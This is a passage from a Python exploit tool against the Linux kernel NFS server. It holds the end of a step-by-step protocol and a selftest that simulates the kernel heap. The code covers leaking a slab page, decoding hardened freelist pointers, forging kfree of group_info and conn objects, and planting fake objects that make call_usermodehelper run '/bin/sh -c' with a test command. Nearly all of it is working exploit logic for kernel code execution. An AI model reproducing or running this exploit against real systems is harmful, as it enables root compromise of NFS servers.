         ours_gi (usage 1, 14/14 gids) -> free_gi (1 vehicle ~17) + OPEN   1
         gi_dead / freed / name_free / conn_dead -> OPEN(layout_<key>)     1
         name_live (wrong kind)       -> release_or_free, then OPEN        1
         conn_ours and key == A       -> free_conn_inline: DESTROY + OPEN in
                                         ONE compound (~166), never a bare
                                         kfree (I3)
         conn_live / conn_foreign / ours_gi_shared / foreign / partial
                                      -> abort that position -> abandon page
       Order is A until it lands, then S, then T.  Bound: A <= K+1 OPENs with
       one leak each (K <= 126 measured), S and T <= 48.
   15  verify (1 leak): layout_A/S/T exact, nx == pr == xp+0x1e0,
       cb == CUMH, complete == 0, plus the spot checks of L4.

L4  trigger  (gate G0: the kernel text slide)
   16  preflight from the last blob, then shutdown(SHUT_WR) + close(X).
   17  LOOKUP + READ the proof file on C0 for 30 s.

TEARDOWN / ABORT
   * disarm every armed slot that still holds GROUP_INFO (1 store on its own
     writer with gi=0): the 90 s lease reaper frees slot creds, and
     put_group_info(GROUP_INFO) faults.
   * never destroy V, the carrier, the OPEN session or X: their slots/names
     are already freed by our forges.
   * close only sockets whose conns are intact (that path is the kernel's own,
     and it is list-safe).
   * after the first kfree of A, exiting closes X: park X in a keeper child
     (fork + sleep) instead of exiting.
   * any trust failure (L5) => park, never free.

ABORT MATRIX (LeakAbort codes)
   echo / short / moved   the reply is not the armed slot         re-arm, no free
   no_base                no anchor vote                          L0b again, no free
   grid                   records off the 0x60 grid              re-arm another t
   ambiguous              two bases of equal weight              no free
   abort/<position>       the target holds a live object          abandon page
   budget                 OPEN / repair / step budget exhausted   park
   lease                  BADSESSION or a dead reply               restart from L0
"""



# ---------------------------------------------------------------------------
# selftest: a synthetic SLUB + a blob renderer + the protocol driven against it
# ---------------------------------------------------------------------------
class FakeK64:
    """A kmalloc-64 slab page with SLAB_FREELIST_HARDENED encoding.

    The freelist is an explicit head-first list; every free chunk's +0x20 holds
    `next ^ s->random ^ swab(addr+0x20)`, the tail holds `0 ^ ... ^ ...`.
    """

    def __init__(self, base, rnd, order=None):
        self.base = base
        self.rnd = rnd
        self.obj = [bytearray(KM64) for _ in range(NCHUNK)]
        self.order = list(range(NCHUNK) if order is None else order)
        self.sync()

    def addr(self, c):
        return self.base + KM64 * c

    def _enc(self, c, nxt):
        return (0 if nxt is None else self.addr(nxt)) ^ self.rnd ^ \
            swab(self.addr(c) + C64_FREEPTR)

    def sync(self):
        for i, c in enumerate(self.order):
            nxt = self.order[i + 1] if i + 1 < len(self.order) else None
            struct.pack_into("<Q", self.obj[c], C64_FREEPTR,
                             self._enc(c, nxt))

    def is_free(self, c):
        return c in self.order

    def pop(self):
        if not self.order:
            return None
        c = self.order.pop(0)
        self.obj[c][:] = b"\x00" * KM64        # INIT_ON_ALLOC_DEFAULT_ON
        self.sync()
        return c

    def alloc_to(self, c, data):
        if c in self.order:
            self.order.remove(c)
            self.sync()
        self.obj[c][:] = b"\x00" * KM64
        self.obj[c][:len(data)] = data[:KM64]

    def kfree(self, c):
        assert c not in self.order, "double free of chunk %d" % c
        self.order.insert(0, c)
        self.sync()

    def page(self):
        return b"".join(bytes(o) for o in self.obj)


class FakeSlotPage:
    """kmalloc-96 page: 42 slot objects at 0x60*k, random index->offset."""

    def __init__(self, base, seed, primed=True, magic=None, gis=None):
        self.base = base
        self.buf = bytearray(0x1000)
        idxs = list(range(NB))
        random.Random(seed).shuffle(idxs)
        self.off_of = {}            # idx -> page offset
        for k, idx in enumerate(idxs):
            self.off_of[idx] = k * SLOT_STRIDE
            o = k * SLOT_STRIDE
            cred = o + SL_CRED
            struct.pack_into("<I", self.buf, o, 1)                    # seqid
            struct.pack_into("<I", self.buf, o + 4, 0)                # status
            struct.pack_into("<I", self.buf, cred + CR_UID, UID0 + idx)
            struct.pack_into("<I", self.buf, cred + CR_GID, 0)
            struct.pack_into("<I", self.buf, cred + CR_FLAVOR, 1)
            gi = (gis or {}).get(idx, 0xFFFF888200000000 + 0x40 * idx)
            struct.pack_into("<Q", self.buf, cred + CR_GROUP_INFO, gi)
            struct.pack_into("<Q", self.buf, cred + CR_PRINCIPAL,
                             0xFFFF888300000000 + 8 * idx)
            struct.pack_into("<I", self.buf, o + SL_DATALEN, 0)
            struct.pack_into("<H", self.buf, o + SL_OPCNT, 0)
            self.buf[o + SL_FLAGS] = FLAG_ARMED if primed else 0
        self.idx_of = {v: k for k, v in self.off_of.items()}

    def obj(self, idx):
        o = self.off_of[idx]
        return bytes(self.buf[o:o + SLOT_STRIDE])

    def set_gi(self, idx, addr):
        o = self.off_of[idx] + SL_CRED + CR_GROUP_INFO
        struct.pack_into("<Q", self.buf, o, addr)

    def blob_from(self, t_idx, arm_tail, wpage):
        """[t+0x47, t+0x47+4096) with t at the given index."""
        t_off = self.off_of[t_idx]
        head = t_off + SL_DATA
        part = bytes(self.buf[head:0x1000])
        nxt = 4096 - len(part)
        # the last 4 bytes the arm copy wrote into t+0x47..t+0x4a
        part = bytearray(part)
        part[0:4] = arm_tail
        return bytes(part) + wpage[:nxt]


def make_conn(addr, xp, ses, cb, pers=None, persp=None, nx=None, pr=None,
              flags=1):
    b = bytearray(KM64)
    struct.pack_into("<QQQ", b, 0, pers if pers is not None else ses + SE_CONNS_OFF,
                     persp if persp is not None else ses + SE_CONNS_OFF, xp)
    struct.pack_into("<QQ", b, CN_NX, nx if nx is not None else xp + XPT_USERS_OFF,
                     pr if pr is not None else xp + XPT_USERS_OFF)
    struct.pack_into("<Q", b, CN_CB, cb)
    struct.pack_into("<Q", b, CN_SES, ses)
    struct.pack_into("<I", b, CN_FLAGS, flags)
    return bytes(b)


def make_gi(magic, idx, usage=1):
    b = bytearray(KM64)
    struct.pack_into("<iI", b, 0, usage, NGIDS)
    for k, g in enumerate(magic.sets[idx]):
        struct.pack_into("<I", b, 8 + 4 * k, g)
    return bytes(b)


class Suite:
    def __init__(self):
        self.n = 0
        self.bad = []

    def ck(self, cond, what):
        self.n += 1
        if cond:
            return True
        self.bad.append(what)
        print("  FAIL  %s" % what)
        return False

    def eq(self, got, want, what):
        return self.ck(got == want, "%s (got %r want %r)" % (what, got, want))

WP64 = 0xFFFF888000001000          # WP = the page physically after the slot page
SLOTBASE = 0xFFFF888000000000
XP_A, SES_A = 0xFFFF888100200000, 0xFFFF888100400000
CB_LOST = 0xFFFFFFFFC09ABE10       # nfsd4_conn_lost, nfsd.ko+0x2fe10


def _buddy(wp=WP64, c1=60, c2=61, xp1=0xFFFF888100600000, ses=SES_A):
    """Two conns of ONE session on TWO transports -- the permanent anchor.

    Their cn_persession entries cross-link to each other's chunk, which is a
    self-contained absolute address inside the window (vote V2).  A's own
    xpt_users stays singleton because the buddy lives on another xprt.
    """
    a1, a2 = wp + KM64 * c1, wp + KM64 * c2
    return {c1: make_conn(a1, xp1, ses, CB_LOST, pers=a2,
                          persp=ses + SE_CONNS_OFF),
            c2: make_conn(a2, xp1, ses, CB_LOST,
                          pers=ses + SE_CONNS_OFF, persp=a1)}


def _world(seed=7, rnd=0x1122334455667788, conns=None, magic=None,
           t_off=ARM_OFF, slot_base=SLOTBASE, buddy=True):
    """A slot page + the kmalloc-64 page physically after it.

    Wiring that makes the fixture faithful to the real thing:
      * WP = slot page + 0x1000, so `base = gi_ptr - offset` and
        `base = WP - B` are the same number;
      * chunk rank = rank of the owning slot in DESCENDING page offset, so the
        slots that are visible for any t_off own the leading chunks of WP
        (that is the 10-30 % adjacency case, made deterministic);
      * a buddy conn pair by default: at t_off 0xF60 there is no slot record
        in the window, so the base can only come from a WP self-pointer.
    """
    magic = magic or Magic(seed=1)
    filler = Magic(seed=999)
    wp = slot_base + 0x1000
    sp = FakeSlotPage(slot_base, seed)
    order = sorted(range(NB), key=lambda i: -sp.off_of[i])
    for rank, idx in enumerate(order):
        sp.set_gi(idx, wp + KM64 * rank)
    k64 = FakeK64(wp, rnd)
    wpage = {}
    for rank, idx in enumerate(order):
        wpage[rank] = make_gi(magic, idx)
    for c in range(NB, NCHUNK):
        wpage[c] = make_gi(filler, c % NB)     # foreign, never ours
    if buddy:
        wpage.update(_buddy(wp))
    wpage.update(conns or {})
    for c in range(NCHUNK):
        k64.alloc_to(c, wpage[c])
    page = b"".join(bytes(wpage[c]) for c in range(NCHUNK))
    return dict(magic=magic, k64=k64, slotpage=sp, wp=wp, wpage=wpage,
                order=order,
                blob=sp.blob_from(sp.idx_of[t_off], b"\x11\x22\x33\x44", page),
                page=page)


def _reblob(w, k64, ctx, arm):
    """Re-read WP after the simulator changed it -- that IS the leak."""
    page = k64.page()
    probe = PageModel(w["blob"], ctx, arm=arm)
    if probe.B is None:                  # the slot page prefix is unparseable
        return probe
    blob = w["blob"][:probe.B] + page[:4096 - probe.B]
    return PageModel(blob, ctx, arm=arm)     # full re-parse, vote included


# ---------------------------------------------------------------------------
def selftest():
    s = Suite()
    magic = Magic(seed=1)
    arm = dict(tail4=b"\x11\x22\x33\x44")

    print("[1] prefix geometry: t_off is recovered from the record grid")
    for t_off in (0x000, 0x060, 0x300, 0xDE0, 0xF00, 0xF60):
        w = _world(t_off=t_off)
        sp = w["slotpage"]
        blob = sp.blob_from(sp.idx_of[t_off], arm["tail4"], w["page"])
        ctx = Ctx(magic=magic)
        win = PageModel(blob, ctx, arm=dict(tail4=arm["tail4"], t_off=t_off))
        s.eq(win.t_off, t_off, "t_off %#x recovered from the blob" % t_off)
        s.eq(win.B, 0x1000 - (t_off + SL_DATA), "B for t_off %#x" % t_off)
        s.eq(len(win.recs), (0xF60 - t_off) // SLOT_STRIDE, "records above t")
        s.ck(win.ok, "base voted at t_off %#x" % t_off)
        if win.ok:
            first = win.recs[0] if win.recs else None
            if first:
                s.eq((win.base + first["o"]) % SLOT_STRIDE, 0,
                     "record on the 0x60 grid")
            s.eq(win.base, SLOTBASE + t_off + SL_DATA, "base == t+0x47")
            s.eq(win.page(), WP64, "WP is the next physical page")
    s.eq(PREFIX_LEN, 89, "0xF60 prefix is 89 bytes (given state)")
    s.eq(N_VIS_FULL, 62, "62 fully visible chunks")
    s.eq(PARTIAL_LEN, 39, "chunk 62 shows 39 bytes")
    # without the buddy, 0xF60 cannot be anchored at all -> that is the reason
    # the protocol must keep a WP self-pointer alive
    w = _world(buddy=False)
    win = PageModel(w["blob"], Ctx(magic=magic), arm=arm)
    s.ck(not win.ok, "t_off 0xF60 with no WP self-pointer: no base, no build")

    # a slot-shaped record inside WP must be refused (two 0x60 grids)
    w = _world()
    blob = bytearray(w["blob"])
    o = 89 + 0x40 * 7                     # chunk 7, inside WP
    struct.pack_into("<I", blob, o + SL_CRED + CR_UID, UID0 + 3)
    struct.pack_into("<I", blob, o + SL_CRED + CR_GID, 0)
    struct.pack_into("<I", blob, o + SL_CRED + CR_FLAVOR, 1)
    struct.pack_into("<Q", blob, o + SL_CRED + CR_GROUP_INFO, WP64)
    win = PageModel(bytes(blob), Ctx(magic=magic), arm=arm)
    s.ck(win.t_off is None, "a slot record inside WP voids the grid")

    print("[2] arm echo / window-boundary trust")
    w = _world()
    sp = w["slotpage"]
    blob = sp.blob_from(sp.idx_of[ARM_OFF], b"\x00\x00\x00\x00", w["page"])
    ctx = Ctx(magic=magic)
    s.eq(PageModel(blob, ctx, arm=dict(tail4=b"\x00\x00\x00\x00")).errors, [],
         "echo matches -> no error")
    bad = PageModel(blob, ctx, arm=dict(tail4=b"\xde\xad\xbe\xef"))
    s.ck(not bad.ok and bad.errors[0][0] == "echo", "echo mismatch -> invalid")
    s.ck(not PageModel(blob[:4000], ctx, arm=arm).ok, "short blob -> invalid")
    s.ck(not PageModel(blob, ctx, arm=dict(tail4=arm["tail4"], t_off=0xDE0)).ok,
         "t_off moved vs the armed value -> invalid")

    print("[3] chunk classifier")
    a = WP64 + KM64 * 5
    s.eq(classify(make_gi(magic, 5), a, ctx)[0], "ours_gi", "live group_info")
    s.eq(classify(make_gi(magic, 5, usage=2), a, ctx)[0], "ours_gi_shared",
         "usage=2 group_info")
    dead = bytearray(make_gi(magic, 5))
    struct.pack_into("<Q", dead, C64_FREEPTR, 0x9E3779B97F4A7C15)
    s.eq(classify(bytes(dead), a, ctx)[0], "gi_dead",
         "freed group_info (the freepointer clobbered gids[6..7])")
    cb = CB_LOST
    s.eq(classify(make_conn(a, XP_A, SES_A, cb), a, ctx)[0], "conn_foreign",
         "conn on a foreign xprt")
    ctx2 = Ctx(magic=magic, ours_xp=[XP_A])
    s.eq(classify(make_conn(a, XP_A, SES_A, cb), a, ctx2)[0], "conn_ours",
         "conn on our socket with a singleton xpt_users")
    d = bytearray(make_conn(a, XP_A, SES_A, cb))
    struct.pack_into("<Q", d, CN_PR, 0x9E3779B97F4A7C15)
    s.eq(classify(bytes(d), a, ctx2)[0], "conn_dead", "freed conn")
    s.eq(classify(make_conn(a, XP_A, SES_A, cb, nx=a + 0x90, pr=a + 0x90),
                  a, ctx2)[0], "conn_live", "live conn, xpt_users not singleton")
    names = {}
    nm = name_S(WP64 + KM64 * 9, 0xFFFFFFFF81000000, 0x1234)
    names[nm] = "S"
    ctx3 = Ctx(magic=magic, ours_xp=[XP_A], names=names)
    s.eq(classify(nm, a, ctx3)[0], "name_live", "our layout_S name")
    nf = bytearray(nm)
    struct.pack_into("<Q", nf, C64_FREEPTR, 0x9E3779B97F4A7C15)
    s.eq(classify(bytes(nf), a, ctx3)[0], "name_free", "released layout_S name")
    s.eq(classify(bytes(KM64), a, ctx3)[0], "freed",
         "zeroed free chunk (freepointer at +0x20)")
    s.eq(classify(b"\x13" * KM64, a, ctx3)[0], "foreign",
         "garbage with a freepointer-shaped word stays foreign")
    s.eq(classify(make_gi(magic, 5)[:32], a, ctx3)[0], "unreadable",
         "partial chunk (c=62)")

    print("[4] base votes")
    c1, c2 = WP64 + KM64 * 4, WP64 + KM64 * 5
    w = _world(conns={4: make_conn(c1, XP_A, SES_A, CB_LOST, pers=c2,
                                   persp=SES_A + SE_CONNS_OFF),
                      5: make_conn(c2, XP_A, SES_A, CB_LOST,
                                   pers=SES_A + SE_CONNS_OFF, persp=c1)})
    ctx4 = Ctx(magic=magic, ours_xp=[XP_A])
    win = PageModel(w["blob"], ctx4, arm=arm)
    s.ck(win.ok, "V2 pair (cn_persession cross-link) votes a base")
    s.eq(win.base, SLOTBASE + W_MOD, "V2 base value")
    s.ck(any(src.startswith("V2") for src, _, _ in win.votes), "V2 is a vote")
    dead_c = WP64 + KM64 * 6
    db = bytearray(make_conn(dead_c, XP_A, SES_A, CB_LOST,
                             nx=dead_c + CN_NX, pr=dead_c + CN_NX))
    struct.pack_into("<Q", db, CN_PERS, POISON1)
    struct.pack_into("<Q", db, CN_PERS_PREV, POISON2)
    struct.pack_into("<Q", db, CN_PR, 0x9E3779B97F4A7C15)
    w = _world(conns={6: bytes(db)}, buddy=False)
    win = PageModel(w["blob"], ctx4, arm=arm)
    s.ck(win.ok, "V4 dead-conn self-link votes a base at t_off 0xF60")
    s.eq(win.base, SLOTBASE + W_MOD, "V4 base value")
    bad = bytearray(db)
    struct.pack_into("<Q", bad, CN_NX, dead_c + CN_NX + 0x40)
    w = _world(conns={6: bytes(bad)}, buddy=False)
    win = PageModel(w["blob"], ctx4, arm=arm)
    s.ck(not win.ok, "a vote off the 0xFA7 modulo is rejected")
    w = _world(t_off=0xDE0)
    win = PageModel(w["blob"], Ctx(magic=magic), arm=dict(tail4=arm["tail4"],
                                                         t_off=0xDE0))
    s.ck(win.ok and any(src.startswith("V1") for src, _, _ in win.votes),
         "V1 slot->gi adjacency votes a base (t_off 0xDE0)")

    print("[5] freepointer decoding / derived s->random")
    w = _world()
    k64 = w["k64"]
    A, S, T = [WP64 + KM64 * c for c in (10, 11, 12)]
    for x in (T, S, A):                       # free order T, S, A
        k64.kfree((x - k64.base) // KM64)
    win = _reblob(w, k64, Ctx(magic=magic), arm)
    rnd, deriv = derive_random(win, [A, S, T])
    s.eq(rnd, k64.rnd, "s->random recovered from two consecutive frees")
    ctxr = Ctx(magic=magic, rnd=rnd)
    win = _reblob(w, k64, ctxr, arm)
    s.eq(len(deriv), 2, "two independent derivations")
    for x in (A, S, T):
        # a freed 14-gid group_info is *named* by its surviving gids, which is
        # strictly better than an anonymous "freed"
        s.eq(win.chunk_of(x).kind, "gi_dead",
             "%s reads back as a freed group_info" % a64(x))
        s.eq(win.chunk_of(x).info["fp"]["next"] in (A, S, T, None), True,
             "%s freepointer decoded to a chunk of this page" % a64(x))
    s.eq(win.chunk_of(A).info["fp"]["next"], S, "A's decoded next is S")
    s.eq(win.chunk_of(S).info["fp"]["next"], T, "S's decoded next is T")
    s.eq(win.chunk_of(A).info["fp"]["how"], "decoded", "decoded, not guessed")

    print("[5b] the anchor (no base can be voted without a WP self-pointer)")
    w = _world(buddy=False)
    win = PageModel(w["blob"], Ctx(magic=magic), arm=arm)
    a = AnchorSM()
    s.eq(a.step(win)["op"], "socket", "no conn in WP -> create one")
    c5 = WP64 + KM64 * 5
    w = _world(buddy=False, conns={5: make_conn(c5, XP_A, SES_A, CB_LOST)})
    ctx5a = Ctx(magic=magic, ours_xp=[XP_A])
    win = PageModel(w["blob"], ctx5a, arm=arm)
    a = AnchorSM(max_bind=2)
    s.eq(a.step(win)["op"], "bind", "one conn, no vote -> bind a second")
    s.eq(a.step(win)["op"], "bind", "second bind still allowed")
    act = a.step(win)
    s.eq(act["op"], "close_socket", "bind budget out -> bootstrap by closing")
    # bootstrap: the kernel's teardown leaves the V4 self-link, so the very
    # next leak votes
    k64 = w["k64"]
    db = bytearray(make_conn(c5, XP_A, SES_A, CB_LOST, nx=c5 + CN_NX,
                             pr=c5 + CN_NX))
    struct.pack_into("<Q", db, CN_PERS, POISON1)
    struct.pack_into("<Q", db, CN_PERS_PREV, POISON2)
    k64.alloc_to(5, bytes(db))
    k64.kfree(5)
    win = _reblob(w, k64, ctx5a, arm)
    s.ck(win.ok, "after the close, the dead conn's self-link votes a base")
    s.eq(win.base, SLOTBASE + W_MOD, "bootstrap base value")
    s.eq(AnchorSM().step(win)["op"], "done", "anchor acquired")
    # the buddy couple is the persistent form
    w = _world()
    win = PageModel(w["blob"], Ctx(magic=magic), arm=arm)
    s.ck(win.ok and any(src.startswith("V2") for src, _, _ in win.votes),
         "the buddy couple votes V2")

    print("[5c] a free head can be the landing pad (no kfree at all)")
    w = _world()
    k64 = w["k64"]
    H = 20
    k64.kfree(H)
    A, S, T = [WP64 + KM64 * c for c in (H, H + 1, H + 2)]
    ctxh = Ctx(magic=magic, rnd=k64.rnd)   # derived in step 3 (test [5])
    win = _reblob(w, k64, ctxh, arm)
    s.eq(win.free_head(), H, "the freed chunk is recognised as the head")
    land = Landing()
    act = land.step(win)
    s.eq(act["op"], "free_gi", "a 3-run of live gis is still preferred")

    print("[6] step 2: landing")
    w = _world()
    k64 = w["k64"]
    ctx = Ctx(magic=magic)
    win = PageModel(w["blob"], ctx, arm=arm)
    land = Landing()
    act = land.step(win)
    s.eq(act["op"], "free_gi", "first action is the forged kfree of G")
    G = land.g["G"]
    run = land.g["chunks"]
    s.eq(G, win.chunks[run[0]].addr, "G is the lowest chunk of the 3-run")
    allruns = win.run_of(3, "ours_gi")
    s.eq(max(win.chunks[c].info["idx"] for c in run),
         min(max(win.chunks[c].info["idx"] for c in r) for r in allruns),
         "the 3-run with the smallest slot indices is chosen")
    k64.kfree((G - k64.base) // KM64)
    win = _reblob(w, k64, ctx, arm)
    s.eq(win.chunk_of(G).kind, "gi_dead", "G reads back as a freed group_info")
    s.eq(land.step(win)["op"], "socket", "G freed -> create one socket")
    xp2 = 0xFFFF888100800000
    k64.alloc_to((G - k64.base) // KM64, make_conn(G, xp2, 0xFFFF888100A00000,
                                                  CB_LOST))
    ctx5 = Ctx(magic=magic, ours_xp=[xp2])
    win = _reblob(w, k64, ctx5, arm)
    act = land.step(win)
    s.eq(act["op"], "adopt", "conn at G is adopted")
    s.eq(Landing.verdict(win, G), "at_G", "verdict at_G")
    s.eq(act["singleton"], True, "the adopted conn has a singleton xpt_users")
    chunk = win.chunk_of(G)
    ok, why = Landing.adopt_ok(win, chunk.c + 1)
    s.eq(ok, win.at(chunk.c + 2).kind == "ours_gi" and
         win.at(chunk.c + 3).kind == "ours_gi", "adopt rule at the +1 chunk")
    k64.alloc_to((G - k64.base) // KM64, b"\x77" * KM64)
    win = _reblob(w, k64, ctx5, arm)
    s.eq(land.step(win)["op"], "replan", "G taken by a foreign object")
    k64.alloc_to((G - k64.base) // KM64,
                 make_conn(G, xp2, 0xFFFF888100A00000, CB_LOST,
                           nx=G + 0x90, pr=G + 0x90))
    win = _reblob(w, k64, ctx5, arm)
    s.eq(land.step(win)["op"], "close_socket",
         "non-singleton conn at G -> close the socket (the kernel frees it)")
    land2 = Landing()
    win = PageModel(w["blob"], Ctx(magic=magic), arm=arm)
    land2.step(win)
    s.eq(land2.step(win)["op"], "abort", "G still ours_gi -> abort, never re-free")
    s.ck("missed" in land2.step(win)["why"], "abort names the missed kfree")

    w = _world()
    k64 = w["k64"]
    ctx = Ctx(magic=magic)
    before = PageModel(w["blob"], ctx, arm=arm)
    pad = before.run_of(3, "ours_gi")[-1][0]
    G = before.chunks[pad].addr
    k64.alloc_to((G - k64.base) // KM64, make_conn(G, 0xFFFF888100800000,
                                                  SES_A, CB_LOST))
    after = _reblob(w, k64, Ctx(magic=magic, ours_xp=[0xFFFF888100800000]), arm)
    s.eq(Landing.attribute(after, before, ["X1"])["socket"], "X1",
         "one socket per leak cycle attributes the landing")
    s.eq(Landing.attribute(after, None, ["X1", "X2"])["ambiguous"], ["X1", "X2"],
         "a lost leak makes every socket ambiguous")
    s.eq(Landing.attribute(after, before, ["X1", "X2"])["socket"], None,
         "two unaccounted sockets -> no attribution")

    print("[7] step 3: reclaim state machine, K = 8 / 40 / 126")
    for K in (8, 40, 126):
        s.ck(_reclaim_scenario(s, K, magic, arm),
             "reclaim converges with K=%d and never frees a foreign chunk" % K)
    print("[7b] refusals")
    connA = WP64 + KM64 * 11
    w = _world(conns={11: make_conn(connA, XP_A, SES_A, CB_LOST, pers=connA,
                                    persp=SES_A + SE_CONNS_OFF)})
    win = PageModel(w["blob"], Ctx(magic=magic), arm=arm)
    sm = ReclaimSM({"A": connA, "S": connA + KM64, "T": connA + 2 * KM64},
                   {"A": b"\x00" * KM64, "S": b"\x00" * KM64,
                    "T": b"\x00" * KM64}, None, Ctx(magic=magic))
    s.eq(sm.decide(win, "A")["op"], "abort",
         "a conn we do not own at A -> abort")
    w = _world(conns={12: make_conn(connA + KM64, 0xFFFF888100900000, SES_A,
                                    CB_LOST, nx=connA, pr=connA)})
    win = PageModel(w["blob"], Ctx(magic=magic), arm=arm)
    sm = ReclaimSM({"A": connA, "S": connA + KM64, "T": connA + 2 * KM64},
                   {"A": b"\x00" * KM64, "S": b"\x00" * KM64,
                    "T": b"\x00" * KM64}, None, Ctx(magic=magic))
    s.eq(sm.decide(win, "S")["op"], "abort", "S holding a live conn -> abort")
    w = _world()
    win = PageModel(w["blob"], Ctx(magic=magic, ours_xp=[XP_A]), arm=arm)
    cA = WP64 + KM64 * 11
    k64 = w["k64"]
    k64.alloc_to(11, make_conn(cA, XP_A, SES_A, CB_LOST))
    win = _reblob(w, k64, Ctx(magic=magic, ours_xp=[XP_A]), arm)
    sm = ReclaimSM({"A": cA, "S": cA + KM64, "T": cA + 2 * KM64},
                   {"A": b"\x00" * KM64, "S": b"\x00" * KM64,
                    "T": b"\x00" * KM64}, None, Ctx(magic=magic))
    s.eq(sm.decide(win, "A")["op"], "free_conn_inline",
         "our conn at A -> free + OPEN in one compound")
    sm.apply("A", sm.decide(win, "A"))
    k64.kfree(11)
    win = _reblob(w, k64, Ctx(magic=magic, ours_xp=[XP_A]), arm)
    s.eq(sm.decide(win, "A")["op"], "open",
         "after that free, A is not a live object -> OPEN only")
    s.eq(sm.decide(win, "A")["op"] != "free_conn_inline", True,
         "A is never freed twice")
    w = _world()
    win = PageModel(w["blob"], Ctx(magic=magic), arm=arm)
    B = WP64 + KM64 * 3
    sm = ReclaimSM({"A": B, "S": B + KM64, "T": B + 2 * KM64},
                   {"A": b"\x00" * KM64, "S": b"\x00" * KM64,
                    "T": b"\x00" * KM64}, None, Ctx(magic=magic))
    s.eq(sm.decide(win, "A")["op"], "free_gi", "A holding a live gi -> free")
    s.eq(sm.decide(win, "S")["op"], "free_gi", "S holding a live gi -> free")
    win.chunks[3].kind = "ours_gi_shared"
    s.eq(sm.decide(win, "A")["op"], "abort", "group_info usage>1 -> abort")

    print("[8] trust gates")
    w = _world()
    prev = PageModel(w["blob"], Ctx(magic=magic), arm=arm)
    s.eq(trust_diff(prev, prev)[1], "ok", "identical leaks -> ok")
    now = PageModel(w["blob"], Ctx(magic=magic), arm=arm)
    for c, k in ((9, "foreign"), (10, "ours_gi_shared"), (11, "foreign")):
        now.chunks[c].kind = k
        now.chunks[c].raw = b"X" * KM64
    ev, verdict, why = trust_diff(prev, now)
    s.eq(verdict, "abort", "3 unexplained changes -> abort")
    s.ck("unexplained" in why, "the abort reason lists the chunks")
    now2 = PageModel(w["blob"], Ctx(magic=magic), arm=arm)
    now2.base += 0x1000
    s.eq(trust_diff(prev, now2)[1], "abort", "window base moved -> abort")
    s.ck(not PageModel(b"", Ctx(magic=magic), arm=arm).ok,
         "empty reply (session gone) -> invalid")
    one = PageModel(w["blob"], Ctx(magic=magic), arm=arm)
    one.chunks[20].kind = "foreign"
    one.chunks[20].raw = b"Y" * KM64
    s.eq(trust_diff(prev, one)[1], "degraded", "1 unexplained change -> degraded")
    # a peer that re-primed a slot: its group_info becomes usage 2 (T3)
    two = PageModel(w["blob"], Ctx(magic=magic), arm=arm)
    two.chunks[21].kind = "ours_gi_shared"
    two.chunks[21].raw = b"Z" * KM64
    s.eq(trust_diff(prev, two)[1], "degraded", "usage>1 is always flagged")

    print("[9] the layouts")
    A = WP64 + KM64 * 20
    S, T = A + KM64, A + 2 * KM64
    na = name_A(dict(pers=SES_A + SE_CONNS_OFF, persp=SES_A + SE_CONNS_OFF),
                XP_A, SES_A, 0xFFFFFFFF8109CDC0, 0xA5A5)
    ns = name_S(T, 0xFFFFFFFF810753D1, 0x1122334455667788)
    nt = name_T(T, 0xFFFFFFFF810753D1, b"id>/srv/nfs/r", tag=0x5A)
    ctx6 = Ctx(magic=magic, names={na: "A", ns: "S", nt: "T"})
    s.eq(u64le(na, CN_NX), XP_A + XPT_USERS_OFF, "A: u.list.next == xpt_users")
    s.eq(u64le(na, CN_PR), XP_A + XPT_USERS_OFF, "A: u.list.prev == xpt_users")
    s.eq(u64le(na, CN_CB), 0xFFFFFFFF8109CDC0, "A: callback = CUMH")
    s.eq(u64le(na, CN_FLAGS), 0, "A: complete == NULL")
    s.eq(u64le(ns, 0), 0xFFFFFFFF810753D1, "S: path = /bin/sh")
    s.eq(u64le(ns, 8), T, "S: argv = T")
    s.eq(u64le(ns, 0x10), T + 0x18, "S: envp = T+0x18 ({NULL})")
    s.eq(u64le(ns, 0x18), 0, "S: wait = 0")
    s.eq(u64le(nt, 0), 0xFFFFFFFF810753D1, "T: argv[0] = /bin/sh")
    s.eq(u64le(nt, 8), T + 0x20, "T: argv[1] = -c")
    s.eq(u64le(nt, 0x10), T + 0x24, "T: argv[2] = cmd")
    s.ck(nt[0x20:0x23] == b"-c\x00" and nt[0x23] == 0x5A, "T: -c plus tag byte")
    s.ck(nt[0x24:0x24 + 13] == b"id>/srv/nfs/r", "T: command at T+0x24")
    s.eq(classify(na, A, ctx6)[0], "name_live", "layout_A is recognised")
    s.ck(chunk_is(name_A(dict(pers=SES_A + SE_CONNS_OFF,
                              persp=SES_A + SE_CONNS_OFF), XP_A, SES_A,
                         0xFFFFFFFF8109CDC0, 0x1234), na, "A"),
         "layout_A matches despite a different nonce")
    s.ck(not chunk_is(ns, na, "A"), "layout_S does not match layout_A")
    tb = {}
    nz = Names(dict(pers=SES_A + SE_CONNS_OFF, persp=SES_A + SE_CONNS_OFF),
               XP_A, SES_A, 0xFFFFFFFF8109CDC0, 0xFFFFFFFF810753D1,
               b"id>/srv/nfs/r", tb)
    s.ck(nz.A() != nz.A(), "two layout_A names differ (OPEN must allocate)")
    s.ck(nz.S(T) != nz.T(T), "S and T names differ")

    print("[9b] trust diagnostics, lease and teardown")
    w = _world()
    prev = PageModel(w["blob"], Ctx(magic=magic), arm=arm)
    s.eq(diagnose(prev, prev)[0], None, "a clean leak diagnoses nothing")
    s.eq(diagnose(prev, PageModel(w["blob"][:4000], Ctx(magic=magic),
                                  arm=arm))[0], "short_reply", "short reply")
    s.eq(diagnose(prev, PageModel(w["blob"], Ctx(magic=magic),
                                  arm=dict(tail4=b"\xde\xad\xbe\xef")))[0],
         "echo_mismatch", "arm echo mismatch")
    s.eq(diagnose(prev, prev, status=E_BADSESSION)[0], "lease_expired",
         "BADSESSION -> the lease expired")
    s.eq(diagnose(prev, prev, status=E_MISORDERED)[0], None,
         "SEQ_MISORDERED is a wrong seqid, not a trust failure")
    s.eq(diagnose(prev, prev, status=E_REPLAY_CACHE)[0], None,
         "nfserr_replay_cache is the healthy case")
    # page recycled: nothing parses any more
    z = bytearray(w["blob"])
    z[:] = b"\x00" * len(z)                    # WP zeroed, prefix intact
    z[0:4] = arm["tail4"]
    gone = PageModel(bytes(z), Ctx(magic=magic), arm=arm)
    s.eq(diagnose(prev, gone)[0], "page_recycled", "all-zero WP -> recycled")
    # anchor lost but the page alive
    alive = PageModel(w["blob"], Ctx(magic=magic), arm=arm)
    alive.chunks[60].kind = "ours_gi"          # keep one recognisable chunk
    alive.base = None
    s.eq(diagnose(prev, alive)[0], "anchor_lost", "anchor gone, WP alive")
    s.ck(keeper_due(None, 0), "keepalive on the first tick")
